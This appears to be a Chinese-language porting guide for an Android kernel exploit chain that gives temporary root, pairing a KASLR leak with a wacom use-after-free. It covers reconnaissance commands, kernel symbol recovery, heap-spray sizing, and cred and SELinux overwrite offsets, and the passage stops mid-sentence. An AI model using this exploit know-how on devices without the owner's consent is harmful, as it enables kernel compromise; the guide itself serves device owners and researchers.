# 适配教程：把 CVE-2026-99491 临时 root 移植到自己的设备

本文面向想把本项目的 **diting（Redmi K50 Ultra，5.10.246）** 临时 root
适配到自己机器的读者。内容综合了仓库里的[diting 移植报告](../port/REPORT.md)、
[KernelSU 符号表报告](../ksu/REPORT.md)、源码、GitHub 上的两个 issue，以及
跨内核代际移植（6.1.x 示例）的通用经验（见文末附录）：

- [Issue #1](https://github.com/KrisTHL181/diting-temp-root/issues/1)：
  Redmi Note 13 Pro 5G（`garnet`）请求支持。维护者没有该设备，建议按仓库
  文档 + AI 编程工具自行移植。
- [Issue #2](https://github.com/KrisTHL181/diting-temp-root/issues/2)：
  Xiaomi 12T Pro（`22081212UG`，代号同为 `diting`，EEA `OS3.0.6.0.VLFEUXM`）。
  它的内核 release 与目标完全一致，kernel 链一路成功到加载 KernelSU 模块，
  但用户态的 `ksud install` / `su` 验证失败。

此外，移植到不同内核代际时还会遇到结构体布局、CFI 类型、tracefs 行为和
SELinux 状态字段的变化；文末附录以 6.1.x 内核为例总结了这些通用注意点，
可以按同样的方法推导自己的内核。

**一句话判断**：先确认你的内核 release 和构建号。**完全相同的 kernel build**
通常不需要重新推导偏移；只有**不同的 kernel build / 不同设备**才做完整移植。
无论哪种情况，都不要跳过“只读 KASLR leak”验证直接跑完整链。

---

## 0. 先读 issue：两个案例分别说明什么

### 0.1 Issue #2：同 release 也可能“kernel 成功、KSU 失败”

把 issue #2 的日志按阶段拆开看：

| 日志现象 | 说明了什么 |
|---|---|
| `Preflight PASS: boot=... uptime=144s selinux=Enforcing` | `diting`、uid 2000、`u:r:shell:s0`、tracefs/uhid 条件满足 |
| `worker.func = 0xffffffe8f543eaf8 slide = 0x28ebc00000` | CVE-2026-98499 泄漏成功；与链接地址差值是 2 MiB 对齐的 KASLR slide |
| `trace pairs=8`、`child cred = ...`、`euid=0` | cred 大小/`CRED_SITE_LOW21`/`BLOB_SITE_LOW21` 命中 |
| `cap_effective=0x5000e0005000e` | cred 字段偏移与重叠写模式正确 |
| `avc: shell setenforce granted` | 72 字节 `avc_node` 的分配站点与 `flags` 偏移正确 |
| `PATCHED=231 MISSING=0`、`finit_module=0`、`module live`、`enforce=1` | KernelSU 模块符号表、vermagic 和加载成功；SELinux 已恢复 Enforcing |
| `GRANT_ROOT fd: rc=-1 errno=1`，随后 `ksud install rc!=0: ... No such file or directory` | **用户态** KernelSU 安装失败，不是内核偏移失败 |
| `su: inaccessible or not found`，最终 `FAILED: no valid uid 0 proof` | 证明脚本依赖 `su -c id`；`su`/`ksud` 没装好，所以判定失败 |
| rootserver 仍输出 `uid=0 euid=0 ctx=u:r:ksu:s0`、`Enforcing` | 内核链已经拿到 root 能力；失败点在 KSU 用户态/管理器 |

日志里的截图显示设备装的是 `com.rifsxd.ksunext`（KernelSU Next），而本项目
提供的是**官方 KernelSU v3.3.1** 的 `libksud.so` / LKM。这很可能就是用户态失败
的原因：模块、`ksud` 和管理器必须配套，不能把官方 v3.3.1 的 `ksud` 和 KernelSU
Next 的管理器混用。还要检查 `/data/adb/ksud` 是否成功创建、`/data/adb` 目录是否
被另一个管理器占用、`su` 软链是否建立。

**结论**：issue #2 的内核偏移实际是匹配的（同 codename、同 release string），
真正要解决的是 KSU 用户态资产/管理器匹配问题。并且再次提醒：失败后不要在同一个
boot 重试，先重启等稳定。

### 0.2 Issue #1：不同设备/不同内核才需要完整移植

Issue #1 请求的是 `garnet`（Redmi Note 13 Pro 5G）。维护者没有机器，明确建议
照着仓库里的研究记录自行移植。完整移植需要：

1. 拿到你设备对应构建的内核镜像并重建符号表；
2. 推导并替换本项目里与 build 绑定的偏移/符号/调用点；
3. 重新生成 KernelSU 符号表；
4. 按“只读 leak → trace → 非 KSU root → KSU”的顺序逐级验证。

下面的教程就是这条完整路线。

---

## 1. 先判断：同一内核构建，还是全新移植？

先做只读检查（见第 3 节）并对比：

| 条件 | 路径 A：同 kernel build | 路径 B：不同 kernel build |
|---|---|---|
| `uname -r` 完整字符串 | 完全一致，包括 `-ab...` 构建号 | 不同 |
| `uname -v` / 内核镜像 hash | 建议一并核对；一致最稳妥 | 不同 |
| `ro.product.device` | 同 codename，或自行改门禁 | 需改设备门禁 |
| kernel 源码/配置 | 预期一致 | 需重新确认 |
| 需要的改动 | 先 `exp leak` 验证符号；主要改设备门禁、文件名、KSU 用户态 | 第 4～6 节的全部步骤 |

**路径 A（例如 issue #2 的 Xiaomi 12T Pro EEA）**：

- 如果 `uname -r` 与 diting 的
  `5.10.246-android12-9-00021-gc9ff65e4f0d7-ab15866348` **逐字节相同**，
  说明内核提交 hash 和构建号都一样，贴合度很高，但仍要跑只读 leak 验证：
  `worker.func` 的运行时地址减去 `SYM_UHID_WORKER` 必须是 2 MiB 对齐，
  且低 12 位与链接地址一致。
- 另取 stock 固件里的内核镜像计算 sha256，与同版本镜像对比更稳；若无法取得，
  至少检查 `uname -v`、`ro.build.version.incremental`、内核 release 后缀。
- 不要因为内核相同就忽略用户态差异：HyperOS 版本、地区版、已装管理器、`/data/adb`
  状态都会影响 KSU 用户态阶段。

**路径 B**：继续读第 4～6 节。不要假设“都是 5.10”或“都是 5.15”就能通用，
更需要核对的是配置（CFI/KASAN/MTE）、修复状态、结构体布局和符号地址。

---

## 2. 风险与硬性前提

### 2.1 风险

- 这是 **exploit 代码**。kmalloc-2k 回收失败可能直接 kernel panic / 重启。
- bootloader 锁定时，硬砖无法靠刷机恢复；请只在自己的、可承受损坏的设备上测试。
- 全程内存修改，不写 boot/system/vendor/recovery/AVB；重启后 root 消失。
- 失败或尝试过 UAF 写之后**不要在同一 boot 重试**；必须重启并等待稳定。
- 绝对不要在 SELinux `Permissive` 下运行；`setenforce` 的 AVC 检查会失效，
  第二次运行可能 deadlock 内核。
- 刚开机不稳定：`run.sh` 只要求 uptime ≥ 60 s，但 diting 实测首次约 90 s
  运行时 panic，633 s 时重试才成功。**开机后等 5–10 分钟**再试。

### 2.2 必须满足的前提

| 前提 | 检查方式 | 不满足时 |
|---|---|---|
| arm64 / aarch64 | `uname -m` / `getprop ro.product.cpu.abi` | 该链仅支持 arm64 |
| 4 KiB 页 | `getconf PAGE_SIZE` 或 `/proc/self/auxv` 对应 AT_PAGESZ | 不是 4 KiB 不要运行 |
| `u:r:shell:s0`、uid 2000 | `id`、`id -Z`、`getenforce` | 需要 adb shell 或经 ADB 启动的 Shizuku；不能用 root 启动 Shizuku |
| SELinux Enforcing | `getenforce` | 先重启；不要在 Permissive 下运行 |
| `/dev/uhid` 可访问 | `ls -l /dev/uhid` | 访问不了则无法构造设备 |
| wacom 驱动可用 | `/proc/modules`、`getprop`、leak 阶段 | 驱动未内建/未加载/已修复则无法继续 |
| tracefs `rss_stat/trigger` 可写、`tracing_on` 可写、`trace_pipe_raw` 可读 | 见第 3 节 | 无法使用 kmem trace 找 cred/AVC 节点 |
| KASAN HW-tags/MTE 未实际启用 | `auxv` 的 `AT_HWCAP2` bit 18 为 0（见 3.3） | 若为 1，stale `input_dev` 可能 tag fault；先停下研究 |
| 未加载过 KernelSU | `/proc/modules` 查 `kernelsu` | 先重启，不要叠加 |
| `panic_on_warn` 适合当前路径 | `/proc/sys/kernel/panic_on_warn` | 当前 direct-vals 链不依赖 fake-cred WARN，但改路线时要检查 |
| 漏洞未修复 | 第 4.4 节检查（例如 5.10.275 修复） | 修复后不要运行 |

---

## 3. 第一步：设备与环境摸底（只读）

先准备一个目录保存证据，并把 `SERIAL` 换成自己设备：

```sh
export SERIAL=<你的 adb serial>
mkdir -p /tmp/port-report
```

### 3.1 一条命令采集基础信息

```sh
{
  echo "== product =="
  adb -s "$SERIAL" shell 'getprop ro.product.device; getprop ro.product.model; getprop ro.build.version.release; getprop ro.build.version.incremental; getprop ro.product.cpu.abi'
  echo "== uname =="
  adb -s "$SERIAL" shell 'uname -a; uname -r; uname -v'
  echo "== id/selinux =="
  adb -s "$SERIAL" shell 'id; id -Z; getenforce'
  echo "== uptime/boot =="
  adb -s "$SERIAL" shell 'cat /proc/uptime; getprop sys.boot_completed'
  echo "== page size =="
  adb -s "$SERIAL" shell 'getconf PAGE_SIZE'
  echo "== uhid/tracefs =="
  adb -s "$SERIAL" shell 'ls -l /dev/uhid /sys/kernel/tracing/tracing_on /sys/kernel/tracing/events/kmem/rss_stat/trigger /sys/kernel/tracing/per_cpu/cpu0/trace_pipe_raw'
  echo "== modules =="
  adb -s "$SERIAL" shell 'cat /proc/modules 2>/dev/null | grep -iE "kernelsu|wacom|hid" || true'
  echo "== panic_on_warn =="
  adb -s "$SERIAL" shell 'cat /proc/sys/kernel/panic_on_warn 2>/dev/null || true'
} | tee /tmp/port-report/env.txt
```

### 3.2 检查 MTE / KASAN HW-tags（决定性检查）

diting 的 `CONFIG_KASAN_HW_TAGS=y` 但实际未启用，因为 `system_supports_mte()`
为 false：`AT_HWCAP2` 的 bit 18（`HWCAP2_MTE`）为 0。用下面的方法读 `auxv`：

```sh
adb -s "$SERIAL" exec-out cat /proc/self/auxv | python3 -c '
import sys, struct
b = sys.stdin.buffer.read()
for i in range(0, len(b), 16):
    t, v = struct.unpack("<QQ", b[i:i+16])
    if t == 26:  # AT_HWCAP2
        print("HWCAP2=%#x MTE_bit18=%s" % (v, bool(v & (1 << 18))))
'
```

- 输出 `MTE_bit18=False`：与 diting 一样，KASAN HW-tags 未生效，UAF 用 stale
  `input_dev` 不会因 tag 直接 fault。
- 输出 `MTE_bit18=True`：先不要跑完整链。需要进一步确认 cmdline/bootconfig、
  `dmesg`（shell 可能 Permission denied）、`/sys/kernel/debug/kasan`；若 HW-tags
  真启用，当前链的回收/写入假设不成立，可能直接 panic。
- 另一种辅助证据：`adb shell cat /proc/cpuinfo | grep -w mte`（若
  `/proc/cpuinfo` 没有 `mte` feature，与 auxv bit18=0 一致）。两个来源冲突时以
  auxv/实际 boot 日志为准。
- 顺带注意 `CONFIG_KFENCE=y`（diting sample_interval=500）会增加低概率 stale
  访问采样风险，不是必然阻塞，但会提高 panic 概率。

### 3.3 检查配置与漏洞状态（能拿到 config 时）

如果 shell 能读 `/proc/config.gz`：

```sh
adb -s "$SERIAL" shell 'zcat /proc/config.gz 2>/dev/null | grep -E "CONFIG_(UHID|HID_WACOM|CFI_CLANG|KCFI|KASAN|KASAN_HW_TAGS|ARM64_MTE|KFENCE|SLUB|SLAB_FREELIST|RANDSTRUCT|SHADOW_CALL_STACK|MODULE_SIG|SECURITY_SELINUX)"'
```

读不到时，从第 4 节取得的内核镜像里用内核源码的 `scripts/extract-ikconfig`
提取。需要关注：

- `CONFIG_UHID`、`CONFIG_HID_WACOM` 必须启用（内建或模块）。
- `CONFIG_CFI_CLANG`：diting 是 **classic `.cfi_jt` thunk 表**，不是 KCFI。
  `SYM_UHID_WORKER` 取的是 `uhid_device_add_worker.cfi_jt`；如果是 KCFI 或
  不同 CFI 实现，需要重新确认 `INIT_WORK` 实际存入的值和间接调用行为。
- `CONFIG_KASAN_HW_TAGS` / `CONFIG_ARM64_MTE`：结合 3.2 的 auxv 结论。
- `CONFIG_RANDSTRUCT`：若开启，结构体字段布局会随机化，不能只照抄源码推导，
  必须用反汇编/BTF 实测。
- `CONFIG_MODULE_SIG_FORCE`：若强制验签，KernelSU 模块可能无法 `finit_module`；
  非 KSU root 仍可能可用。
- 修复状态：CVE-2026-99491 的修复进入 5.10.275（5.10.262 仍未修复）。如果
  release 已包含修复或厂商 backport 了 `rcu_dereference` / `guard(rcu)`，链不通。
  静态核对见 4.4。

### 3.4 关于 `vuln_precheck_known[]`

仓库保留了 `tool/src/vuln_precheck.h`（上游的已知 release 门禁和 tracefs/
`panic_on_warn` 检查）。当前 diting 版本的 `exp.c` 没有直接调用它，但上游或
你改过的版本可能启用。移植完成后，应把新的**完整 release 字符串**加入
`vuln_precheck_known[]`；正式使用不要长期依赖 `--force` / `VULN_FORCE=1`
绕过确认。`run.sh check` 和下面的只读检查仍是必需的。

---

## 4. 第二步：取得目标内核镜像并重建符号

### 4.1 获取与设备完全匹配的镜像

只使用自己设备对应的官方固件/OTA（或你已确认同构建的镜像），不要拿别的
firmware 版本凑数：

1. 从官方 OTA（`payload.bin`）提取 `boot.img`（以及必要时 `vendor_boot.img`
   / `init_boot.img`）：
   - `payload-dumper-go payload.bin`（或等价 payload dumper）。
   - 小米/高通 5.10 设备的核心通常位于 `boot.img`；若 `magiskboot unpack`
     解不出 kernel，再试 `vendor_boot` / `init_boot`。
   - 如果已有一台**经授权、已 root** 的设备，也可以只读拉取当前 slot 的 boot
     分区：
     ```sh
     adb -s "$SERIAL" exec-out "su -c 'cat /dev/block/by-name/boot_a'" > boot_a.img
     adb -s "$SERIAL" exec-out "su -c 'cat /proc/config.gz'" > config.gz
     ```
     注意：只读拉取也要遵守设备授权/法律边界；普通无 root 设备应走官方 OTA。
     不同设备的分区名/布局不同（`boot`、`boot_a`/`boot_b`、`vendor_boot`、
     `init_boot` 等），按 `ls /dev/block/by-name` 确认；kernel 偏移和大小可从
     Android boot header（magic `ANDROID!`，header version/size 字段）解析，
     再用 `dd` 或 `magiskboot` 提取。
2. 解包：
   ```sh
   magiskboot unpack boot.img
   # 产物中应有 kernel（有时还有 ramdisk.cpio）
   ```
   若 kernel 是压缩镜像，用内核源码的 `scripts/extract-vmlinux kernel`
   展开；必要时 `file kernel` 确认类型（有些设备是未压缩 raw Image，起始
   `MZ` 或 ARM64 Image header，此时按 boot header 偏移 `dd` 出来即可）。
3. 核对字符串并保存 hash：
   ```sh
   strings kernel | grep -m1 'Linux version'
   strings kernel | grep -F ' SMP preempt mod_unload' | head
   sha256sum kernel | tee /tmp/port-report/kernel.sha256
   ```
   `Linux version` 里的 release 必须与设备 `uname -r` 完全一致；同时记录
   `uname -v` 里的构建时间/编号，以及 release 末尾的 `-ab...` 构建号。

> 说明：`strings` 找不到时说明镜像被压缩，先用 `extract-vmlinux` 解压；
> 不要直接对压缩文件跑符号工具。

### 4.2 用 vmlinux-to-elf 重建符号 ELF

厂商 GKI 内核通常只有 kallsyms 没有完整调试符号。用
[vmlinux-to-elf](https://github.com/marin-m/vmlinux-to-elf) 从内核镜像重建
带 `.symtab` 的 ELF：

```sh
python3 -m pip install --user vmlinux-to-elf   # 或 pipx install vmlinux-to-elf
vmlinux-to-elf kernel vmlinux.elf
file vmlinux.elf
readelf -S vmlinux.elf | head -30
nm -n vmlinux.elf | wc -l
nm -n vmlinux.elf | grep -E ' (uhid_device_add_worker|selinux_state|init_cred|prepare_creds|commit_creds|input_handle_event)(\.cfi_jt)?$'
```

diting 的参考情况：重建出约 143,275 个符号，链接基址
`0xffffffc008000000`，`.kernel` 段起始即基址。另一个 6.1.157 构建的参考：
重建约 103,622 个符号、38.9 MB ELF、基址同为 `0xffffffc008000000`，
`vmlinux-to-elf` 在宿主机上耗时约 50 s，并会提示“offsets 全是绝对地址”
之类警告但仍可用。你设备上的符号数/基址/名字可能不同，**一切以 `nm` 输出
和反汇编为准**。

保存产物与 hash：

```sh
sha256sum vmlinux.elf | tee /tmp/port-report/vmlinux.elf.sha256
```

> 注意：这是“从 kallsyms 重建的符号 ELF”，符号值是链接期虚拟地址，足以按名
> 解析符号；不是带 DWARF 的完整 vmlinux，不能当调试信息/relocation 源使用。
> 如果你能拿到厂商带调试信息的 vmlinux 更好，但要核对其 build id 与目标镜像
> 一致，不能跨构建复用。

### 4.3 用 BTF 直接读结构体布局（如果有）

如果目标内核开了 `CONFIG_DEBUG_INFO_BTF=y`，优先用 BTF 拿 `struct` 大小和
字段偏移，比人工从反汇编猜要快且准（但最终仍要用反汇编核对实际被访问的字段，
避免 BTF 与代码路径理解不一致）：

- 设备上通常有 `/sys/kernel/btf/vmlinux`，可先尝试只读拉取：
  ```sh
  adb -s "$SERIAL" exec-out cat /sys/kernel/btf/vmlinux > vmlinux.btf
  # 若 shell 无权限而设备已有授权的 root/可读副本，也可用其拷贝到 /data/local/tmp
  adb -s "$SERIAL" exec-out "su -c 'cat /sys/kernel/btf/vmlinux'" > vmlinux.btf
  ```
  实践中：shell 直接读可能被拒，可经已有授权的 `su` 先写到
  `/data/local/tmp/` 再 `adb exec-out` 拉取；`/proc/kallsyms` 即使 `su` 也可能
  Permission denied，但 boot 分区、`/proc/config.gz`、`/sys/fs/selinux/policy`
  可能可以只读拉出。没有 root 的设备用 OTA 里的镜像提取 `.BTF`/config 即可。
- 也可以从匹配的内核镜像/完整 vmlinux 提取 `.BTF`（取决于你拿到的镜像格式）。
- 查看结构体：
  ```sh
  bpftool btf dump file vmlinux.btf format c | grep -n -A40 'struct input_dev {'
  # 或（若工具支持原始 BTF）：
  pahole -F btf -C input_dev vmlinux.btf
  ```
  宿主机没有 `bpftool`/`pahole` 时，可以写一个小 Python 脚本按 BTF 格式解析
  `vmlinux.btf`（提取需要类型的 `size` 和成员 `offset/bitfield`），同样能
  得到精确偏移。关键结构的 BTF 查询对象包括：`struct input_dev`、
  `struct input_handle`、`struct input_handler`、`struct cred`、
  `struct task_struct`、`struct uhid_device`、`struct wacom`/`struct wacom_wac`/
  `struct wacom_shared`、`struct selinux_state`、`struct avc_node`、
  `struct rq`。
- 参考数据（6.1.157）：BTF 给出 `sizeof(input_dev)=0x648 (1608)`、
  `evbit@0x28`、`swbit@0xc8`、`sw@0x1d0`、`event@0x1f0`、`grab@0x1f8`、
  `event_lock@0x200`、`h_list@0x5d0`、`num_vals@0x5f0/0x5f4`、`vals@0x5f8`、
  `inhibited@0x620`；`input_handle` 大小 `0x50 (80)`（diting 5.10 为 72，
  5.15 为 88），且 6.1 没有 `handle_events` 字段；`cred` 大小 `0xb0`、
  `caps@0x28..0x50`；`wacom_wac.shared@0x318`、`shared.touch_input@0x10`、
  `shared.is_touch_on@0x29`；`selinux_state` 的 `initialized@2`、
  `restore_value=0x00010000`；`task_struct.real_cred@0x830`、`cred@0x838`、
  `comm@0x848`。这些值与 5.10.246 的 diting **不同**，再次说明不能跨 build
  照抄；跨 5.10/5.15/6.1/6.18 时必须每个字段重新从 BTF/反汇编取。

### 4.4 确认漏洞路径与缓解措施

在投入推导前，先静态确认链的两半在你的内核里还存在：

- **CVE-2026-98499（KASLR leak）**：`wacom_wac_pen_serial_enforce()` 存在，
  通过 forged ToolSerial usage 数组按 `uhid + 88 + 4*index` 读取 32 位并经
  `EV_MSC/MSC_SERIAL` 送到 evdev。diting 里它在 `wacom_sys.c` 且被内联进
  `wacom_raw_event`（`0xffffffc00916a55c`）。
- **CVE-2026-99491（UAF）**：`wacom_remove_shared_data()` 只清
  `shared->touch` / `shared->pen`，没有清 `shared->touch_input`；pad 侧
  `wacom_wac_event()` 仍通过 `shared->touch_input` 调 `input_event()`。
  diting 的偏移：`shared@wacom_wac+0x328`、`touch_input@shared+0x10`，
  `wacom_remove_shared_data` 在 `0xffffffc00916ebe0`。

可用 `nm` + `objdump`/`llvm-objdump`（或 Ghidra/IDA）看关键函数：

```sh
nm -n vmlinux.elf | grep -E 'wacom_(remove_shared_data|wacom_event|raw_event)|wacom_wac_pen_serial_enforce|uhid_char_write|input_handle_event'
# NDK 的 llvm-objdump 或 apt 的 aarch64-linux-gnu-objdump
llvm-objdump -d --no-show-raw-insn --disassemble-symbols=wacom_remove_shared_data vmlinux.elf | head -80
```

若函数已不存在、或 `remove_shared_data` 已用 `rcu_dereference`/清零
`touch_input`、或 `wacom_wac_pen_serial_enforce` 已加上边界检查，说明目标已修复
或做过 backport，**不要继续**。若 `wacom` 是模块，还要确认模块是否在同一
kernel build（本链按内建/symbol 地址设计，模块场景需要额外处理）。

---

## 5. 第三步：推导并填写适配常量

### 5.0 先了解代码里真正用到的常量

`port/diting-5.10.246.profile.json` 记录了大量推导值，但当前 5.10 direct-vals
链在 `tool/src/exp.c` 中实际引用的是下面这些（其余比如
`SYM_EVDEV_EVENTS`、`SYM_SELINUX_STATE`、`init_cred`、`per_cpu_offset`、
`runqueues`、`input_dev_list` 等在这里只作为 profile 记录或注释；其中
`init_cred` 会被 KernelSU 符号表用到）：

| 类别 | 常量 / 位置 | diting 5.10.246 参考值 | 推导方法 |
|---|---|---|---|
| KASLR | `SYM_UHID_WORKER` (`exp.c`) | `0xffffffc00983eaf8` | `nm` 找 `uhid_device_add_worker.cfi_jt`；确认 `INIT_WORK` 存的是它 |
| uhid leak | `gen_rdesc()` / `leak_word()` 的 index | `2288`、`2289` | `(uhid.worker.func_off - 88) / 4`；diting 为 `(9240-88)/4` |
| uhid leak | `EXTRACT_BASE` (`leakgen.c`) / 注释中的 `88` | `88` | 从 `wacom_wac_pen_serial_enforce` 与 uhid 布局核对 |
| `input_dev` | `DEV_EVBIT` / `DEV_SWBIT` | `40` / `200` | 反汇编 `input_event` / `input_handle_event` |
| `input_dev` | `DEV_SW` / `build_direct_uaf` 中的 `0x1d0` | `464` | `input_handle_event` 的 EV_SW 路径读 inline `sw[]`；注意代码里用的是字面量 `0x1d0` |
| `input_dev` | `DEV_NUM_VALS` / `DEV_MAX_VALS` / `DEV_VALS` | `1504` / `1508` / `1512` | `input_handle_event` 的 vals 写路径 |
| 回收 | `SPRAY_LEN` / `SPRAY_PAIRS` | `1664` / `24` | 目标 cache 大小 - `skb_shared_info`；见 5.2 |
| cred trace | `CRED_REQ` | `0xa8` | `sizeof(struct cred)`；trace 的 `bytes_req` |
| cred trace | `CRED_SITE_LOW21` | `0x18585c` | `prepare_creds` 里 cred 分配调用的返回地址 `& 0x1fffff` |
| blob trace | `BLOB_SITE_LOW21` | `0xbc868` | `security_prepare_creds` / blob 分配的调用返回地址 low21 |
| blob trace | `BLOB_REQ_MIN/MAX` | `24` / `32` | blob 请求大小范围；diting `bytes_req=24`、分配 bucket 32 |
| AVC trace | `AVC_SITE_LOW21` | `0xc44e0` | `avc_alloc_node` 里 `kmem_cache_alloc` 的返回地址 low21 |
| AVC 节点 | `avc_node` 大小 / `avd.flags` 偏移 | `72` / `node+28` | 源码 + 反汇编 `avc_alloc_node` / `avc_denied` |
| cred 写 | `R+0x10`（euid oracle）等 | 见 5.3 | `struct cred` 字段偏移：euid@0x14、sgid@0x10 等 |
| KSU | `KSU_SYMS_DEFAULT` / `KSU_KO_DEFAULT` | `/data/local/tmp/ko-syms-5.10.246-diting.txt` / `ksu-a12.ko` | 按 KMI/设备重命名 |

> 先检查 5.10 与 5.15 的已知差异，不要直接照抄 5.15 profile：diting 上
> `sizeof(input_dev)=1584`（5.15 为 1576）、`DEV_H_LIST=1472`（5.15 为 1488）、
> 5.10 没有 `inhibited` 字段、`sizeof(cred)=0xa8`（5.15 为 0xb0）。

### 5.1 KASLR 泄漏：桥接符号、uhid 布局与 index

1. 在 `vmlinux.elf` 中找 `uhid_device_add_worker`：
   ```sh
   nm -n vmlinux.elf | grep -i 'uhid_device_add_worker'
   ```
   在 classic CFI 构建里会有 `.cfi_jt` thunk；确认 `uhid` 初始化路径
   （`INIT_WORK` 写入 `uhid->worker.func`）存的是 thunk 地址。把该链接期地址
   填到 `SYM_UHID_WORKER`。如果构建没有 `.cfi_jt`（KCFI 或其他 CFI 实现），
   要看反汇编确认实际存入 `worker.func` 的值是什么，再把那个链接地址作为
   `SYM_UHID_WORKER`，并同步评估 CFI/KCFI 对链的影响。
2. 核对 `struct uhid_device` 布局（可结合同版本 `drivers/hid/uhid.c` 源码和
   反汇编）：
   - diting 5.10.246：`input_buf@80`、`input2.size@84`、`input2.data@86`、
     `waitq.head@4472`、`worker@9216`、`worker.func@9240`。
   - 泄漏公式：`wacom_wac_pen_serial_enforce()` 按 usage index 读
     `uhid + 88 + 4*index`。
   - 因此 worker.func 的 index = `(9240 - 88) / 4 = 2288`，高 32 位用
     index 2289。若你的 uhid 布局变了，重新算这两个 index，并同步
     `exp.c` 中 `leak_word(2288, ...)` / `leak_word(2289, ...)`、`gen_rdesc()`
     的 usage 计算，以及 `leakgen.c` 的 `EXTRACT_BASE`。
3. 验证 descriptor 与读取行为：
   - 泄漏用 descriptor 是 Digitizer/Pen，含 ToolSerial usage 数组，report id 1、
     InRange 1 字节 + 32-bit serial，总 report 6 字节。
   - diting 上 `wacom_wac_pen_serial_enforce` 读 `data + 2 + 4*j`，所以同一
     INPUT2 payload 的 `data[4*j+2]` 写入可读回。
   - 先用 `exp leak --cpu 0`（只读，不写内核）验证，见第 7 节。
4. 校验 slide：`slide = leaked_worker - SYM_UHID_WORKER` 应当
   - `leaked_worker >> 48 == 0xffff`；
   - 低 12 位与 `SYM_UHID_WORKER` 一致；
   - **整体 2 MiB（`0x200000`）对齐**。代码里的 `leak` 分支目前只断言前两项，
     你应手动检查 `slide % 0x200000 == 0`；若不对齐，极可能是链接地址或
     kernel build 不匹配，立即停止，不要进入写阶段。
5. `UHID_WAITQ_SELF=0x1178`、waitq self index 1096 是旧 anchor 路径/记录值；
   当前 direct-vals 主链不依赖它，但若你复用旧锚点方案需重新按布局推导。

### 5.2 `input_dev` 字段与 kmalloc-2k 回收

**推导方法**（建议以反汇编为主，源码对照为辅）：

- 在 `input_handle_event` / `input_event` / `input_sync` 反汇编中识别：
  - `dev->evbit`：`input_event()` 的 `is_event_supported` 读 `+0x28`（40）；
  - `dev->swbit`：EV_SW 分支读 `+0xc8`（200）；
  - `dev->sw[]`：inline 状态位图在 `+0x1d0`（464）；
  - `dev->vals` 写入路径：num_vals `+0x5e0`（1504）、max_vals `+0x5e4`
    （1584 附近）、vals 指针 `+0x5e8`（1512）。
- 确认编译器是否把相关访问内联/重排；不同编译器版本可能改变代码形状，
  但结构体字段偏移不变。
- 找 `input_allocate_device()`/`devm_input_allocate_device()` 中分配
  `struct input_dev` 的大小（diting 为 `0x630 = 1584`）以确认落入哪个
  kmalloc cache（1584 → `kmalloc-2048`）。若分配 size 落在别的 bucket（例如
  >2048），spray 的对象大小和 cache 都要改。
- `build_direct_uaf()` 里 `dev->sw[]` 用的是硬编码 `0x1d0`，不是
  `DEV_SW` 宏；改布局时两处都要改（最好统一用宏）。
- 5.10 没有 `inhibited` 字段，`input_handle_event` 也不检查它；不要套用
  6.18 记录的 `c_off_*`/`kcfi_*`/`inhibited_off`。
- **跨内核代际差异要单独核对**：6.1.157 的 BTF 显示
  `sizeof(input_dev)=0x648 (1608)`（仍落入 kmalloc-2k），evbit/swbit/sw 仍是
  0x28/0xc8/0x1d0，但 `num_vals/max_vals/vals` 在 `0x5f0/0x5f4/0x5f8`
  （比 diting 的 0x5e0/0x5e4/0x5e8 后移 16 字节），并多了 `inhibited@0x620`；
  同时 `input_handle` 大小 80、没有 `handle_events` 字段，6.1 的调用路径是
  `input_pass_values -> input_to_handler -> handler->event`（而不是 6.18 的
  `handle_events`）。这些差异会让直接照搬的假对象/回调写法失效，必须按
  BTF + 反汇编重新推导。

**计算 `SPRAY_LEN`**（diting 5.10.246 实测）：

- `input_dev` 大小 1584 → `kmalloc-2048`。
- skb 数据分配：`__alloc_skb` 计算
  `(SPRAY_LEN + 0x1bf) & ~63`；`SPRAY_LEN=1664` 时为 `2048`，
  正好同一 cache。
- `sizeof(struct skb_shared_info)` 在这套配置下为 `384`（`0x180`），
  `__alloc_skb` 中可见 `ksize - 0x180`；数据区为 `2048 - 384 = 1664`。
- `unix_stream_sendmsg` 在 skb 对象偏移 0 处拷贝 payload，因此 payload 的
  字节 `i` 直接落在对象偏移 `i`。
- 换设备时要核对 `skb_shared_info` 大小（配置/内核版本可能不同）和目标
  cache 大小，重新算 `SPRAY_LEN = cache_size - aligned(sizeof(skb_shared_info))`
  （并验证 `__alloc_skb` 的分配公式与 `unix_stream_sendmsg` 是否仍从 0 偏移
  拷贝）。`SPRAY_PAIRS=24` 是 socketpair 数量，与对象布局无关；
  `--spread 8192 600` 是运行时调参，不是静态常量。

**descriptor 注意**：UAF 触发和写入用 `TOUCHONOFF`（0x0454）pad descriptor、
report `{0x02, 0x02}`，写入固定的
`05 00 0e 00 00 00 00 00`（`{EV_SW, SW_MUTE_DEVICE, 0}`）；如果换成 PoC 的
`MUTE_DEVICE` descriptor，`is_touch_on` 初值为 true，得到 value 1，会把
cred/AVC 依赖的字改坏。

### 5.3 cred、blob、AVC 调用点与 cred 字段偏移

#### 结构体与写偏移

- `sizeof(struct cred)` 对 diting 5.10 是 `0xa8`（`CRED_REQ`）；用源码
  `include/linux/cred.h` 和 `prepare_creds` / `commit_creds` 反汇编确认。
- diting 参考字段偏移（`cred` 基址起）：
  ```
  usage@0x00   uid@0x04  gid@0x08  suid@0x0c  sgid@0x10
  euid@0x14    egid@0x18 fsuid@0x1c fsgid@0x20 securebits@0x24
  cap_inheritable@0x28  cap_permitted@0x30  cap_effective@0x38
  cap_bset@0x40          cap_ambient@0x48    security@0x78
  user@0x80    user_ns@0x88  group_info@0x90 usage(rcu)@0x98
  ```
- 代码里所有硬编码写偏移都依赖这些字段：
  - `euid oracle`：在 `R+0x10` 写 switch 字，使 `sgid` 变 `0x000e0005`、
    `euid` 变 0；子进程回读 `geteuid()`。如果字段偏移变了，这个地址要重算。
  - caps 重叠写：`R+0x2e`、`+0x32`、`+0x36`、`+0x3a`、`+0x3e`（以及
    permitted/bset 相关组合）；需要从新的 `cap_permitted`/`cap_effective`/
    `cap_bset` 偏移推导。不要只改 `CRED_SITE_LOW21` 却漏改这些。
  - credited `ruid/gid` 清零：`R+0x4`；`egid/fsuid`：`R+0x18`；
    `fsuid`：`R+0x1c`（后面打开 `enforce` 文件依赖 fsuid=0）。如果
    `uid/gid/euid/fsuid` 偏移变了，逐一调整。
- 如果配置改变了 `security` 字段前的字段数量（例如特殊安全选项/调试选项），
  用 `grep` + 反汇编逐字段核对，不能照抄 diting 常量。

#### 调用点 low21（trace 过滤）

trace 里 `kmem_cache_alloc` / `kmalloc` 记录的 `call_site` 是调用者返回地址；
